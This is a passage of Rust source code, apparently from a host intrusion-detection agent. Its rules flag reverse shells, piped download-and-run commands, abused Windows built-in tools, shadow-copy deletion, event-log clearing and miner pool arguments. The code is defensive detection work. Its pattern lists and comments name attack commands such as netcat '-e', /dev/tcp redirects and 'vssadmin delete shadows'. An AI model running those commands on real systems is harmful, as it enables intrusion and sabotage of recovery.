#[derive(Clone, Copy, Debug, PartialEq)]
enum Runs<'a> {
    /// Whatever arrives on its standard input.
    Stdin,
    Script(&'a str),
    /// Code in its arguments, a module, or nothing at all.
    Other,
}

fn unix_shell(name: &str) -> bool {
    is_shell(name) && !matches!(name, "cmd" | "powershell" | "pwsh")
}

/// `None`: not a shell or an interpreter. `args`: without the program's name.
fn runs<'a>(name: &str, args: &[&'a str]) -> Option<Runs<'a>> {
    let shell = unix_shell(name);
    let is = |program: &str| shells::versioned(name, program);
    // Options that give the code, or run none; those with a value, in the
    // same word or the next; those with one only in the same word.
    let (code, value, rest) = if shell {
        ("c", "", "")
    } else if is("python") {
        ("cmVh", "WX", "")
    } else if is("perl") {
        ("eEcvVh", "I", "MmFxiCD")
    } else if is("ruby") {
        ("echv", "rICE", "xKWTiF")
    } else if is("php") {
        ("rFBREimvlhSsw", "dcz", "")
    } else {
        return None;
    };
    let named = |file: Option<&&'a str>| match file {
        None | Some(&("/dev/stdin" | "/dev/fd/0" | "/proc/self/fd/0")) => Runs::Stdin,
        Some(f) => Runs::Script(f),
    };
    let mut it = args.iter();
    while let Some(arg) = it.next() {
        if *arg == "-" && !shell {
            return Some(Runs::Stdin);
        }
        if matches!(*arg, "-" | "--") {
            // `php -- a b`: arguments for the program on standard input.
            return Some(if is("php") {
                Runs::Stdin
            } else {
                named(it.next())
            });
        }
        if let Some(long) = arg.strip_prefix("--") {
            match long {
                "version" | "help" | "run" | "file" => return Some(Runs::Other),
                "rcfile" | "init-file" if shell => {
                    it.next();
                }
                _ => {}
            }
            continue;
        }
        let plus = || arg.strip_prefix('+').filter(|_| shell);
        let Some(options) = arg.strip_prefix('-').or_else(plus) else {
            return Some(named(Some(arg)));
        };
        if shell {
            if options.contains('c') {
                return Some(Runs::Other);
            }
            if options.contains('s') {
                return Some(Runs::Stdin);
            }
            // `-o pipefail`, `-eo pipefail`
            for _ in options.matches(['o', 'O']) {
                it.next();
            }
            continue;
        }
        for (i, o) in options.char_indices() {
            if o == 'f' && is("php") {
                let attached = Some(&options[i + 1..]).filter(|f| !f.is_empty());
                return Some(named(attached.as_ref().or_else(|| it.next())));
            }
            if code.contains(o) {
                return Some(Runs::Other);
            }
            if value.contains(o) && i + o.len_utf8() == options.len() {
                it.next();
            }
            if value.contains(o) || rest.contains(o) {
                break;
            }
        }
    }
    Some(Runs::Stdin)
}

/// The arguments of a process, without its name. Exact for a shell that was
/// read as it started; else the words of the command line.
fn arguments(p: &ProcInfo) -> Vec<&str> {
    match &p.shell {
        Some(s) if !s.argv.is_empty() && is_shell(&norm_name(&s.name)) => {
            s.argv.iter().skip(1).map(String::as_str).collect()
        }
        _ => p.cmdline.split_whitespace().skip(1).collect(),
    }
}

/// True when `cmd` appears in `c` as a command word followed by a space
/// (start of line, or after a separator or a path), so "nc " matches in
/// "|nc 10.0.0.1" or "/bin/nc " but not in "rsync ".
fn has_cmd(c: &str, cmd: &str) -> bool {
    let pat = format!("{} ", cmd);
    c.match_indices(&pat).any(|(i, _)| {
        c[..i]
            .chars()
            .next_back()
            .is_none_or(|b| matches!(b, ' ' | '|' | ';' | '&' | '/' | '(' | '\'' | '"' | '`'))
    })
}

/// How PHP and Ruby run what came over a socket.
const RUNS_WHAT_CAME: &[&str] = &[
    "exec",
    "system",
    "passthru",
    "popen",
    "proc_open",
    "spawn",
    "eval",
    "assert",
    "/bin/",
    "`",
];
const RUBY_RUNS: &[&str] = &["%x", "open3", "pty."];
/// (`eval { ... }` catches errors.)
const PERL_RUNS: &[&str] = &[
    "exec",
    "system",
    "`",
    "qx",
    "eval $",
    "eval <",
    "open(stdin",
    "open stdin",
    "fdopen",
];
const PYTHON_RUNS: &[&str] = &[
    "subprocess",
    "pty.",
    "dup2",
    "/bin/",
    "popen",
    "system(",
    "exec(",
    "execl",
    "execv",
    "spawn",
    "getoutput",
    "eval(",
];
/// How Python joins its socket to what it starts. Without one of these it
/// connects and starts something, as when it waits for a database.
const PYTHON_JOINS: &[&str] = &[
    "recv", "makefile", "fileno", "dup2", "stdin", "pty.", "rfile", "<&", ">&",
];

/// Does this program join a shell to the network, going by what it was given?
/// `reads`: code for its standard input. `sent_on`: what it prints goes to a
/// shell.
fn joins_a_shell(program: &str, args: &[&str], reads: &str, sent_on: bool) -> Option<&'static str> {
    let given = format!("{} {}", args.join(" "), reads).to_ascii_lowercase();
    let has = |s: &str| given.contains(s);
    let any = |words: &[&str]| words.iter().any(|w| given.contains(w));
    if program.starts_with("socat")
        && (has("exec:") || has("system:"))
        && any(&["tcp", "openssl", "udp"])
    {
        return Some("socat bridging a program to the network");
    }
    // Without its stream, or the socket below it, only the port is tried.
    if matches!(program, "powershell" | "pwsh")
        && has("net.sockets.tcpclient")
        && any(&["getstream", ".client"])
    {
        return Some("PowerShell TCP client shell");
    }
    // Only code from the command line: what a script is given is text. And a
    // socket alone is a question about the network, as in a health check. A
    // shell needs a program at its end as well.
    if reads.is_empty() && !matches!(code::given(program, args), Some((Given::Code(_), _))) {
        return None;
    }
    let is = |interpreter: &str| program.starts_with(interpreter);
    if is("python") && has("socket") && (sent_on || any(PYTHON_RUNS) && any(PYTHON_JOINS)) {
        return Some("python socket shell one-liner");
    }
    if is("perl") && has("socket") && (sent_on || any(PERL_RUNS)) {
        return Some("perl socket shell one-liner");
    }
    if is("php") && has("fsockopen") && (sent_on || any(RUNS_WHAT_CAME)) {
        return Some("php socket shell one-liner");
    }
    if is("ruby") && has("tcpsocket") && (sent_on || any(RUNS_WHAT_CAME) || any(RUBY_RUNS)) {
        return Some("ruby socket shell one-liner");
    }
    None
}

/// Returns a description when the command line looks like a reverse shell.
/// `cmdline` is the raw command line: netcat's `-c`/`-e` (run a program) and
/// `-C` (send CRLF) differ only in case.
///
/// Only a shell runs such a line, and only what is not in quotes there, and
/// only the program itself understands such arguments. Any other is given
/// text: somebody looks for `bash -i >& /dev/tcp/...` in the documents of an
/// application.
pub fn reverse_shell(name: &str, cmdline: &str) -> Option<&'static str> {
    // (`busybox sh -c ...`)
    if matches!(name, "busybox" | "toybox") {
        let (_, rest) = cmdline.trim_start().split_once(' ')?;
        let name = norm_name(basename(rest.split_whitespace().next()?));
        return reverse_shell(&name, rest).filter(|_| !name.ends_with("box"));
    }
    let words: Vec<&str> = cmdline.split_whitespace().collect();
    let raw = |s: &str| cmdline.contains(s);
    if matches!(
        name,
        "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd"
    ) && (raw(" -e ") || raw(" -c ") || raw("--exec") || raw("--sh-exec"))
    {
        return Some("netcat running a program for a remote peer");
    }
    let text = match name {
        // (A shell on the other side runs it.)
        "ssh" => line::of_ssh(cmdline)?,
        // (It has other quotes, and a path in it has backslashes.)
        "cmd" => {
            let c = cmdline.to_ascii_lowercase();
            let given = c.split_once("/c ").or(c.split_once("/k "))?.1;
            let at = ["powershell", "pwsh"].iter().find_map(|p| given.find(p))?;
            return joins_a_shell("powershell", &[&given[at..]], "", false);
        }
        _ if line::is_unix(name) => line::of_shell(cmdline)?,
        _ => return joins_a_shell(name, words.get(1..)?, "", false),
    };
    let redirects = [">&", "<>", "<&"].iter().any(|r| text.contains(r));
    match line::sockets(text) {
        Sockets::Runs => return Some("shell redirected to a /dev/tcp network socket"),
        Sockets::Talks if redirects => {
            return Some("shell redirected to a /dev/tcp network socket")
        }
        _ => {}
    }
    let c = line::without_text(text).to_ascii_lowercase();
    if c.contains("mkfifo") && ["nc", "ncat", "telnet"].iter().any(|n| has_cmd(&c, n)) {
        return Some("named-pipe netcat shell");
    }
    line::programs(text).iter().find_map(|r| {
        let args: Vec<&str> = r.args.iter().map(String::as_str).collect();
        joins_a_shell(&r.name, &args, &r.reads, r.sent_on)
    })
}

/// The words of the command `text` begins with, up to where that command
/// ends, without quotes, redirections and the brackets of a group.
fn command_words(text: &str) -> Vec<&str> {
    let b = text.as_bytes();
    let end = (0..b.len()).find(|&i| match b[i] {
        b';' | b'|' | b'\n' | b'`' | b')' => true,
        // Not in `2>&1` or `&>file`.
        b'&' => !(i > 0 && matches!(b[i - 1], b'>' | b'<')) && b.get(i + 1) != Some(&b'>'),
        _ => false,
    });
    let mut out = Vec::new();
    let mut words = text[..end.unwrap_or(b.len())].split_whitespace();
    while let Some(w) = words.next() {
        // `sh>/dev/null` is `sh`, `2>&1` nothing, `<(...)` an argument.
        let w = match w.find(['<', '>']) {
            Some(i) if !w[i..].starts_with("<(") => {
                if w.ends_with(['<', '>']) {
                    words.next();
                }
                let before = w[..i].trim_end_matches('&');
                if before.bytes().all(|b| b.is_ascii_digit()) {
                    continue;
                }
                before
            }
            _ => w,
        };
        let w = w
            .trim_start_matches(['\\', '"', '\'', '(', '{'])
            .trim_end_matches(['"', '\'', '}']);
        if !w.is_empty() {
            out.push(w);
        }
    }
    out
}

/// `NAME=value` before a command.
fn assignment(w: &str) -> bool {
    w.split_once('=').is_some_and(|(n, _)| {
        !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// Programs that run the one named after them, and which of their options
/// have a value in the next word.
fn launcher(program: &str) -> Option<&'static str> {
    Some(match program {
        "sudo" | "doas" => "ugphCTrtUD",
        "env" => "uC",
        "nice" => "n",
        "timeout" => "ks",
        "exec" | "nohup" | "setsid" | "command" | "time" | "busybox" => "",
        _ => return None,
    })
}

/// The program a command runs, behind `sudo` and the like, and its arguments.
fn program_in<'a, 'w>(words: &'w [&'a str]) -> Option<(String, &'w [&'a str])> {
    let mut i = 0;
    loop {
        let w = words.get(i)?;
        i += 1;
        if assignment(w) {
            continue;
        }
        let program = norm_name(basename(w));
        let Some(value) = launcher(&program) else {
            return Some((program, &words[i..]));
        };
        while let Some(o) = words.get(i).and_then(|w| w.strip_prefix('-')) {
            i += 1;
            // `-u root`, `-iu root`, `--user root`; not `-uroot`.
            let at = o
                .find(|c| value.contains(c))
                .filter(|_| !o.starts_with('-'));
            let short = at.is_some_and(|i| i + 1 == o.len());
            if short || matches!(o, "-user" | "-group" | "-chdir" | "-unset") {
                i += 1;
            }
        }
        if program == "timeout" {
            i += 1;
        }
    }
}

/// Does the command after a pipe run what it is sent? `Some(true)`: it is a
/// shell. An interpreter counts only without code or a script of its own:
/// `| python3 -m json.tool` reads data.
fn runs_what_it_reads(after_pipe: &str) -> Option<bool> {
    let words = command_words(after_pipe);
    let (program, args) = program_in(&words)?;
    match runs(&program, args)? {
        _ if unix_shell(&program) => Some(true),
        Runs::Stdin => Some(false),
        _ => None,
    }
}

/// Does this part of a command line (in lower case) decode something?
fn decodes(part: &str) -> bool {
    part.split([';', '&', '\n', '(', '`']).any(|command| {
        let mut words = command
            .split_whitespace()
            .map(|w| w.trim_matches(['"', '\'']))
            .skip_while(|w| !matches!(basename(w), "base64" | "openssl" | "xxd"));
        let Some(program) = words.next() else {
            return false;
        };
        match basename(program) {
            // -d, -di, -D (macOS), --decode
            "base64" => words.any(|w| {
                w.starts_with("--d")
                    || (w.starts_with('-') && !w.starts_with("--") && w.contains('d'))
            }),
            // `enc -d`, `base64 -d`, `aes-256-cbc -d`
            "openssl" => words.any(|w| w == "-d"),
            _ => words.any(|w| w.starts_with("-r")),
        }
    })
}

/// `sh <(curl ...)`: a shell or interpreter given a download as its script.
/// `diff <(curl a) <(curl b)` and `compare.sh <(curl a)` only read it.
fn runs_substitution(cmdline: &str) -> bool {
    cmdline.match_indices("<(").any(|(i, _)| {
        // Up to the next one at most: anyone can write a line full of them.
        let inner = &cmdline[i + 2..];
        let inner = inner.split("<(").next().unwrap_or("");
        let inner = inner.split(')').next().unwrap_or("");
        if !inner.contains("curl ") && !inner.contains("wget ") {
            return false;
        }
        let command = &cmdline[..i];
        let from = command.rfind([';', '|', '&', '\n', '(', '`']);
        let words: Vec<&str> = command[from.map_or(0, |f| f + 1)..]
            .split_whitespace()
            // `bash < <(curl ...)`
            .filter(|w| *w != "<")
            .map(|w| w.trim_matches(['"', '\'', '\\']))
            .collect();
        let mut words = &words[..];
        loop {
            while let Some((&("do" | "then" | "else" | "if" | "{" | "!"), rest)) =
                words.split_first()
            {
                words = rest;
            }
            let Some((program, args)) = program_in(words) else {
                return false;
            };
            // `bash -c "sh <(...)"`: the command is the one after `-c`.
            let code = args
                .iter()
                .position(|w| w.starts_with('-') && !w.starts_with("--") && w.ends_with('c'));
            let runs_code = matches!(program.as_str(), "su" | "runuser")
                || (unix_shell(&program) && runs(&program, args) == Some(Runs::Other));
            match code.filter(|_| runs_code) {
                Some(at) => words = &args[at + 1..],
                None => {
                    return matches!(program.as_str(), "." | "source")
                        || runs(&program, args) == Some(Runs::Stdin);
                }
            }
        }
    })
}

/// A shell's command line that sends a download or decoded data to a program
/// that runs it. Pure text: a pipeline typed at a prompt or inside a script
/// is in no command line (see `Pipes`).
fn piped_code(cmdline: &str) -> Option<&'static str> {
    let c = cmdline.to_ascii_lowercase();
    let (mut fetched, mut decoded, mut from) = (false, false, 0);
    for (i, _) in c.match_indices('|') {
        let part = &c[from..i];
        from = i + 1;
        fetched = fetched || part.contains("curl ") || part.contains("wget ");
        decoded = decoded || decodes(part);
        let after = &cmdline[i + 1..];
        // `a || b` runs b if a fails; `>|` writes to a file.
        if after.starts_with('|') || c[..i].ends_with(['|', '>']) || !(fetched || decoded) {
            continue;
        }
        match runs_what_it_reads(after.strip_prefix('&').unwrap_or(after)) {
            Some(true) if fetched => return Some("download piped straight into a shell"),
            Some(true) => return Some("decoded payload piped into a shell"),
            Some(false) if fetched => return Some("download piped straight into an interpreter"),
            Some(false) => return Some("decoded payload piped into an interpreter"),
            None => {}
        }
    }
    runs_substitution(cmdline).then_some("download handed to a shell or interpreter as its script")
}

/// Returns a description when the command line abuses a built-in tool to
/// download or run code. `cmdline` is the raw command line: options differ
/// in case (`python3 -m`, `perl -M`).
pub fn lolbin(name: &str, cmdline: &str) -> Option<&'static str> {
    let c = cmdline.to_ascii_lowercase();
    let has = |s: &str| c.contains(s);
    match name {
        "powershell" | "pwsh" => {
            let code = commands::encoded(cmdline);
            let hides = code.is_some_and(|code| !commands::opens_a_page(&code));
            if has("frombase64string") || hides {
                return Some("PowerShell running an encoded command");
            }
            if has("downloadstring") || has("downloadfile") || commands::cradle(cmdline) {
                return Some("PowerShell download cradle");
            }
        }
        "certutil" if has("-urlcache") || has("-decode") => {
            return Some("certutil used to fetch or decode a payload")
        }
        "mshta" if has("http") || has("javascript:") || has("vbscript:") => {
            return Some("mshta running remote script")
        }
        "regsvr32" if has("/i:http") || has("scrobj") => {
            return Some("regsvr32 scriptlet execution")
        }
        "rundll32" if has("javascript:") => return Some("rundll32 running script"),
        "bitsadmin" if has("/transfer") => return Some("bitsadmin download"),
        _ => {}
    }
    // (What curl or a script is given is no command, and neither is what
    // stands in quotes: it can be what a visitor typed.)
    if line::is_unix(name) {
        return piped_code(&line::without_text(line::of_shell(cmdline)?));
    }
    if is_shell(name) {
        return piped_code(cmdline);
    }
    None
}

/// A command that sabotages recovery. Only the tool itself or a Windows
/// shell counts: anyone can put these words in another program's arguments.
fn ransomware_prep(name: &str, c: &str) -> Option<&'static str> {
    let has = |s: &str| c.contains(s);
    let shell = matches!(name, "cmd" | "powershell" | "pwsh");
    let runs = |tool: &str| name == tool || (shell && has(tool));
    if runs("vssadmin") && has("delete") && has("shadows") {
        return Some("deleting volume shadow copies");
    }
    if runs("wmic") && has("shadowcopy") && has("delete") {
        return Some("deleting volume shadow copies");
    }
    if runs("wbadmin") && has("delete") && has("catalog") {
        return Some("deleting the backup catalog");
    }
    if runs("bcdedit") && has("recoveryenabled") && has(" no") {
        return Some("disabling Windows recovery");
    }
    None
}

/// The program is one of the recovery tools that ship with Windows, at the
/// path Windows installs them to. The path comes from the kernel, so a
/// look-alike elsewhere (or on another system) does not pass.
fn windows_recovery_tool(exe: &str) -> bool {
    let e = exe.to_ascii_lowercase();
    let Some(rest) = e
        .strip_prefix(|c: char| c.is_ascii_alphabetic())
        .and_then(|r| r.strip_prefix(":\\windows\\"))
    else {
        return false;
    };
    let Some(file) = rest
        .strip_prefix("system32\\")
        .or_else(|| rest.strip_prefix("syswow64\\"))
    else {
        return false;
    };
    matches!(
        file,
        "vssadmin.exe" | "wbadmin.exe" | "bcdedit.exe" | "wbem\\wmic.exe"
    )
}

/// A command that clears Windows event logs. Only the programs that can run
/// one count: anyone can put these words in another program's arguments, and
/// some services show text from a remote client in their process title. Even
/// so this is only an attempt (it fails without administrator rights), so it
/// must not contain the host. `log.cleared` does, from the event Windows
/// writes when a log really was cleared.
fn clears_event_log(name: &str, c: &str) -> bool {
    let wevtutil_clear = || {
        c.split(|ch: char| ch.is_whitespace() || "\"'&|;(){}".contains(ch))
            .any(|w| w == "cl" || w == "clear-log")
    };
    match name {
        "wevtutil" => wevtutil_clear(),
        "cmd" => c.contains("wevtutil") && wevtutil_clear(),
        // `wmic process call create "wevtutil cl System"`, or WMI's own
        // `wmic nteventlog ... call ClearEventLog`.
        "wmic" => (c.contains("wevtutil") && wevtutil_clear()) || c.contains("cleareventlog"),
        "powershell" | "pwsh" => {
            (c.contains("wevtutil") && wevtutil_clear())
                || c.contains("clear-eventlog")
                || c.contains("remove-eventlog")
        }
        _ => false,
    }
}

/// A folder of Windows where everybody can put files.
pub(super) fn open_place(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    [
        "\\users\\public\\",
        "\\windows\\temp\\",
        "\\$recycle.bin\\",
        "\\perflogs\\",
    ]
    .iter()
    .any(|d| p.contains(d))
}

fn suspicious_path(exe: &str) -> Option<Severity> {
    let e = exe.to_ascii_lowercase();
    if cfg!(windows) {
        if open_place(exe) {
            return Some(Severity::High);
        }
        if e.contains("\\appdata\\local\\temp\\") {
            return Some(Severity::Medium);
        }
        return None;
    }
    for p in [
        "/tmp/",
        "/var/tmp/",
        "/dev/shm/",
        "/run/shm/",
        "/private/tmp/",
        "/private/var/tmp/",
        "/users/shared/",
    ] {
        if e.starts_with(p) {
            return Some(Severity::High);
        }
    }
    None
}

/// A program with a hidden name, or in a hidden directory, among the system's
/// own files. Home directories, `/opt`, `/srv`, `/var` and `/usr/local` are
/// full of harmless ones (`~/.cargo/bin`, nvm), and Nix names every program
/// it wraps `.name-wrapped`, in `/nix/store`.
fn hidden_in_system(exe: &str) -> bool {
    let exe = exe
        .trim_end_matches(" (deleted)")
        .trim_end_matches(".dpkg-tmp");
    let under = |dirs: &[&str]| dirs.iter().any(|d| exe.starts_with(d));
    under(&[
        "/usr/", "/bin/", "/sbin/", "/lib/", "/lib32/", "/lib64/", "/libx32/", "/etc/", "/boot/",
        "/dev/",
    ]) && !under(&["/usr/local/", "/usr/src/", "/dev/shm/"])
        && exe
            .split('/')
            .any(|c| c.starts_with('.') && !matches!(c, "." | ".."))
}

/// The file in a temp location that a service's child runs: the program, or
/// the script an interpreter was given. (A process named as a shell is
/// `proc.service_shell`'s; one named after its script is not.)
fn dropped_file(p: &ProcInfo) -> Option<String> {
    if suspicious_path(&p.exe).is_some() {
        return Some(p.exe.clone());
    }
    if is_shell(&norm_name(&p.name)) {
        return None;
    }
    let args: Vec<&str> = p.cmdline.split_whitespace().skip(1).collect();
    match runs(&norm_name(program_name(&p.exe)), &args)? {
        Runs::Script(f) if suspicious_path(f).is_some() => Some(f.to_string()),
        _ => None,
    }
}

fn service_dropped(p: &ProcInfo, service: &ProcInfo, file: &str, known_as: &str) -> Finding {
    base("proc.service_dropped_exe", Severity::High, format!("{} started a program from a temp location: {} (pid {})", service.name, file, p.pid), p)
        // Per file, not per process: it may be started for every request.
        .key(format!("{}|{}", known_as, file))
        .detail(format!(
            "The service process '{}' (pid {}) started '{}', which lies in a directory anyone can write to. This is how a web shell runs what it dropped without starting a shell. Some applications do unpack a helper there and run it (jave2 does this with ffmpeg).",
            service.name, service.pid, file
        ))
        .ev("dropped", file)
        .ev("service", &service.name)
        .ev("service_pid", service.pid)
        .ev("service_cmdline", crate::util::clip(&service.cmdline, 300))
}

pub(super) fn base(rule: &str, sev: Severity, title: String, p: &ProcInfo) -> Finding {
    Finding::new(rule, sev, title)
        .key(format!("{}|{}", p.pid, p.start))
        .ev("pid", p.pid)
        .ev("ppid", p.ppid)
        .ev("process", &p.name)
        .ev("exe", &p.exe)
        .ev("cmdline", crate::util::clip(&p.cmdline, 1000))
        .ev("user", &p.user)
}

/// Is it told to mine for a pool? Programs that read or pass on text can be
/// given such an address by whoever looks for it.
fn joins_a_pool(name: &str, p: &ProcInfo) -> bool {
    const POOL: &[&str] = &["stratum+tcp://", "stratum+ssl://"];
    /// Web sites that look something up for everybody use these.
    const LOOKS_UP: &[&str] = &[
        "whois",
        "host",
        "nslookup",
        "dig",
        "ping",
        "ping6",
        "traceroute",
        "tracepath",
        "mtr",
        "ffprobe",
        "yt-dlp",
        "youtube-dl",
    ];
    const OPTIONS: &[&str] = &[
        "-o",
        "-p",
        "-f",
        "-url",
        "--url",
        "-pool",
        "--pool",
        "--server",
        "-uri",
        "--uri",
        "--stratum",
        "--host",
    ];
    let named = |w: &str| POOL.iter().any(|s| w.to_ascii_lowercase().starts_with(s));
    let text = || is_shell(name) || reads_text(name) || LOOKS_UP.contains(&name);
    if !POOL
        .iter()
        .any(|s| p.cmdline.to_ascii_lowercase().contains(s))
        || text()
    {
        return false;
    }
    let args = real_arguments(p);
    let args = args.unwrap_or_else(|| p.cmdline.split_whitespace().map(str::to_string).collect());
    let option = |w: &str| OPTIONS.contains(&w.to_ascii_lowercase().as_str());
    args.len() == 2 && named(&args[1])
        || args.windows(2).any(|w| option(&w[0]) && named(&w[1]))
        || (args.iter()).any(|w| {
            w.split_once('=')
                .is_some_and(|(o, to)| option(o) && named(to))
        })
}

/// Does `proc.attack_tool` report this program, and how bad is that?
pub(super) fn attack_tool(p: &ProcInfo, cfg: &Config) -> Option<Severity> {
    let (name, tool_name) = (norm_name(&p.name), norm_name(basename(&p.exe)));
    let extra_bad = cfg.detect.bad_process_names.iter().any(|b| {
        let b = norm_name(b);
        b == name || b == tool_name
    });
    if extra_bad
        || matches_any(&name, TOOLS_CRITICAL)
        || matches_any(&tool_name, TOOLS_CRITICAL)
        || joins_a_pool(&name, p)
    {
        return Some(Severity::Critical);
    }
    let high = |n: &str| matches_any(n, TOOLS_HIGH) || called_like(n, TOOLS_HIGH_WORD);
    (high(&name) || high(&tool_name)).then_some(Severity::High)
}

/// Stands for what is more than is read. (No argument can have this in it.)
pub(super) const CUT: &str = "\0";

/// The arguments of a process one by one, its name first, as the program got
/// them. `None`: it has ended or runs something else by now, or this system
/// only tells the whole line.
#[cfg(target_os = "linux")]
pub(super) fn real_arguments(p: &ProcInfo) -> Option<Vec<String>> {
    const MOST: usize = 256;
    let b = crate::util::read_capped(format!("/proc/{}/cmdline", p.pid), CMDLINE)?;
    let stat = crate::util::read_lossy(format!("/proc/{}/stat", p.pid))?;
    let (_, _, start) = parse_stat(&stat)?;
    // (`sh -c "exec x"` is `x` a moment later, in the same process.)
    let same = one_line(&b).starts_with(p.cmdline.trim_end_matches("..."));
    if b.is_empty() || p.start == 0 || start != p.start || !same {
        return None;
    }
    let mut all = b.strip_suffix(b"\0").unwrap_or(&b).split(|c| *c == 0);
    let arg = |a: &[u8]| crate::util::clip(&String::from_utf8_lossy(a), 1000);
    let mut out: Vec<String> = all.by_ref().take(MOST).map(arg).collect();
    if all.next().is_some() || b.len() as u64 == CMDLINE {
        out.push(CUT.into());
    }
    Some(out)
}

/// (Windows only has the line. In it, what has a space is quoted.)
#[cfg(not(target_os = "linux"))]
pub(super) fn real_arguments(p: &ProcInfo) -> Option<Vec<String>> {
    (cfg!(windows) && !p.cmdline.is_empty()).then(|| quoted_words(&p.cmdline))
}

#[cfg(any(not(target_os = "linux"), test))]
fn quoted_words(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let (mut word, mut inside, mut any) = (String::new(), false, false);
    let mut chars = line.chars().chain([' ']).peekable();
    while let Some(c) = chars.next() {
        match c {
            '\\' if chars.peek() == Some(&'"') => word.extend(chars.next()),
            '"' => (inside, any) = (!inside, true),
            c if c.is_whitespace() && !inside => {
                if any || !word.is_empty() {
                    out.push(std::mem::take(&mut word));
                }
                any = false;
            }
            c => word.push(c),
        }
    }
    out
}

/// Evaluate every process rule against one process. Pure, so it is testable.
/// `by`: who started each of the ancestors, as far as that was asked.
fn evaluate_by(
    p: &ProcInfo,
    ancestors: &[&ProcInfo],
    by: &[StartedBy],
    cfg: &Config,
) -> Vec<Finding> {
    evaluate_on(p, ancestors, by, cfg, cfg!(windows))
}

#[cfg(test)]
pub fn evaluate(p: &ProcInfo, ancestors: &[&ProcInfo], cfg: &Config) -> Vec<Finding> {
    evaluate_by(p, ancestors, &[StartedBy::System; 3], cfg)
}

/// `windows`: this host runs Windows. Rules about Windows' own tools apply
/// only there: elsewhere anyone can name a script `wevtutil`, and an agent
/// that contains at high would cut the host off for it.
fn evaluate_on(
    p: &ProcInfo,
    ancestors: &[&ProcInfo],
    by: &[StartedBy],
    cfg: &Config,
    windows: bool,
) -> Vec<Finding> {
    let service_at = |i: usize| service(ancestors[i], by.get(i).copied().unwrap_or_default(), cfg);
    let mut out = Vec::new();
    let name = norm_name(&p.name);
    if cfg.allow.process_names.iter().any(|n| norm_name(n) == name)
        || (!p.exe.is_empty()
            && cfg
                .allow
                .process_paths
                .iter()
                .any(|pre| below(&p.exe, pre, cfg!(windows))))
    {
        return out;
    }
    let c = p.cmdline.to_ascii_lowercase();
    let line = line::of_process(p);

    if let Some(why) = reverse_shell(&name, &line) {
        out.push(
            base("proc.reverse_shell", Severity::Critical, format!("Reverse shell: {} (pid {})", p.name, p.pid), p)
                .detail(format!("Command line matches a reverse-shell pattern: {}. This hands an interactive shell to a remote machine.", why)),
        );
    }

    // A shell forks before it runs a command: for a moment there are two of
    // it, and the first is judged.
    let copy = ancestors.first().is_some_and(|a| {
        !p.cmdline.is_empty() && (&a.name, &a.exe, &a.cmdline) == (&p.name, &p.exe, &p.cmdline)
    });
    if is_shell(&name) && !copy {
        // The nearest service; but one that only seems to be a service, or is
        // none of the web tier, does not hide a web service above it. A
        // process can take any name.
        let mut found: Option<(usize, &ProcInfo, Service)> = None;
        for (i, a) in ancestors.iter().take(3).enumerate() {
            // Two levels are looked at. Where the service may run commands,
            // the shell it runs them in is not one of them: whether that
            // stays or turns into the command depends on the shell.
            let commands = || listed_as(a).iter().any(|n| shells::expected(n, cfg));
            if i == 2 && !(is_shell(&norm_name(&ancestors[1].name)) && commands()) {
                continue;
            }
            if let Some(s) = service_at(i) {
                let certain = s.web && s.doubt.is_none();
                if certain || found.is_none() {
                    found = Some((i, a, s));
                }
                if certain {
                    break;
                }
            }
        }
        if let Some((i, a, s)) = found {
            // Each shell on its own command: one started by an allowed
            // shell is not allowed because of that.
            let names = listed_as(a);
            let command = shells::command_of(p);
            let allowed = command.as_deref().ok().and_then(|c| {
                let mut names = names.iter();
                names.find_map(|n| shells::allowed(c, n, i == 0, cfg))
            });
            out.push(match allowed {
                Some(by) => allowed_shell(p, a, &by),
                None => service_shell(p, a, s, command, &names, i == 0, cfg),
            });
        }
    }

    let (tool, tool_name) = (attack_tool(p, cfg), norm_name(basename(&p.exe)));
    if tool == Some(Severity::Critical) {
        out.push(
            base("proc.attack_tool", Severity::Critical, format!("Known malicious tool running: {} (pid {})", p.name, p.pid), p)
                .detail("The process name or command line matches a known cryptominer, credential dumper or implant."),
        );
    } else if tool.is_some() {
        out.push(
            base(
                "proc.attack_tool",
                Severity::High,
                format!(
                    "Offensive security tool running: {} (pid {})",
                    p.name, p.pid
                ),
                p,
            )
            .detail("The process name matches a well-known offensive security tool."),
        );
    } else if let Some(f) = tool_script(p) {
        out.push(f);
    } else if called_like(&name, TOOLS_MEDIUM) || called_like(&tool_name, TOOLS_MEDIUM) {
        out.push(
            base("proc.attack_tool", Severity::Medium, format!("Network scanner running: {} (pid {})", p.name, p.pid), p)
                .key(same_key(&["scanner", &name, &same_program(&p.exe)]))
                .detail("The program looks for open ports or weak spots on other machines. Administrators and monitoring use it too, so the same program of the same user is reported once. An intruder uses it to find out where to go next."),
        );
    }

    if let Some(why) = ransomware_prep(&name, &c).filter(|_| windows) {
        // A shell's command line only mentions the tool. If it really runs,
        // the tool is a process of its own.
        let sev = if windows_recovery_tool(&p.exe) {
            Severity::Critical
        } else {
            Severity::High
        };
        out.push(
            base(
                "proc.ransomware_prep",
                sev,
                format!("Recovery sabotage: {} (pid {})", p.name, p.pid),
                p,
            )
            .detail(format!(
                "Command line is {}. Ransomware does this right before encrypting.",
                why
            )),
        );
    }
    if windows && clears_event_log(&name, &c) {
        out.push(
            base(
                "log.clear_attempt",
                Severity::High,
                format!("Command to clear an event log: {} (pid {})", p.name, p.pid),
                p,
            )
            .detail("A process was started with a command that clears Windows event logs. If it succeeds, Windows records that and log.cleared is raised as well."),
        );
    }
    if let Some(why) = lolbin(&name, &line) {
        let mut f = base(
            "proc.lolbin",
            Severity::High,
            format!("Suspicious use of {} (pid {})", p.name, p.pid),
            p,
        )
        .detail(format!(
            "{}. Built-in tools are abused this way to fetch and run attacker code.",
            why
        ));
        let code = matches!(name.as_str(), "powershell" | "pwsh")
            .then(|| commands::encoded(&p.cmdline))
            .flatten();
        // Management tools do this all day on Windows, each time the same way.
        if windows {
            let parent = ancestors.first().map_or("", |a| a.exe.as_str());
            let what = without_numbers(code.as_deref().unwrap_or(&p.cmdline));
            f = f.key(same_key(&[&same_program(parent), &what]));
        }
        out.push(f.ev(
            "decoded",
            crate::util::clip(&code.unwrap_or_default(), 1000),
        ));
    }

    if !p.exe.is_empty() {
        if memory::is(&p.exe) {
            // A memfd always reads "(deleted)", so it is judged here only.
            out.push(memory::fileless(p));
        } else if deleted_outside_system(&p.exe) {
